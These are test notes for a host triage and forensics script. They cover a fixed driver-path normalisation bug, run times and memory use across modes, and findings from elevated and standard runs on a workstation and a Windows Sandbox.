The first run missed W40, and the miss was in the collector: the service was created with a full
path, Windows stores it as `\??\C:\Users\Public\...`, `Win32_SystemDriver` returns it in that
NT form, and the check treated a path it could not open as nothing to judge. The image path is
now normalised (`\??\`, `\SystemRoot\`, a path relative to the Windows folder, quotes) before
it is tested or hashed, with seven unit cases in `tests/Test-Driver.ps1`; the second run raised
both findings. Every other stand-in came out as in the 1.15.0 round, and the run took 31 seconds
with `-All`. The Sandbox has 155 running or auto-start drivers; 151 were hashed.

On the developer workstation (not elevated), `drivers` checked 223 driver files in 3.7 to 4.1
seconds and found nothing, and `hashes` hashed 330 files,
219 of them drivers, in 3 seconds. A feed holding the SHA-256 of `ACPI.sys` from that run raised one High IOC
finding naming the hash, which is the path a known-vulnerable driver takes. A full `-All` run,
two runs each: 72 and 76 seconds and a peak working set of 430 to 442 MB before, 76 and 78
seconds and 448 to 473 MB after.

The Linux module checks were measured with `tests/test-kernel-modules.sh` (taint letters,
`/proc/modules` flags, a loaded module with no file) and on a clean Linux VM, where they raised
nothing. A forced or unsigned module was not loaded on a test host for this round.

### `-Quick` on a workstation (1.14.0)

Windows 11, not elevated, three runs in a row: 15.4 s, 11.6 s and 10.9 s (the first run reads
from a cold disk). The slowest modules were `useractivity` (2.2 to 3.4 s) and `persistence` (2.8
to 3.1 s); `network`, which writes `external_ips.txt` since 1.13.0, took 0.9 to 2.3 s.

### The same workstation as administrator (1.14.0)

Windows 11, elevated, `-All`, 58 seconds, exit 0, no error. With administrator the run read what a
standard user cannot: the Security log (process-creation events present, but without the command
line, so the 4688 check had 36 events and nothing to judge), the Defender state (real-time
protection on, tamper protection on) and its six exclusions, none of them in a folder the
autostart rules treat as risky. The Security log, at its 20 MB default, reached back two weeks.

43 findings, all Review. 23 came from `obfscan` reading the developer's own projects and test
scripts in Desktop and Temp, one was the 22,233 executables an Android and Gradle tool chain keeps
in AppData, eight were scripts the user had started from the shell, and the rest are the owner's
own software and settings, to be confirmed by the owner rather than by this page. Two exposed
collector defects, both fixed after 1.14.0:
four `wsl.exe ... -e ...` processes of Docker Desktop read as PowerShell encoded commands, and the
downloaded copy of `Tatar.ps1` itself reported as a script from the internet.
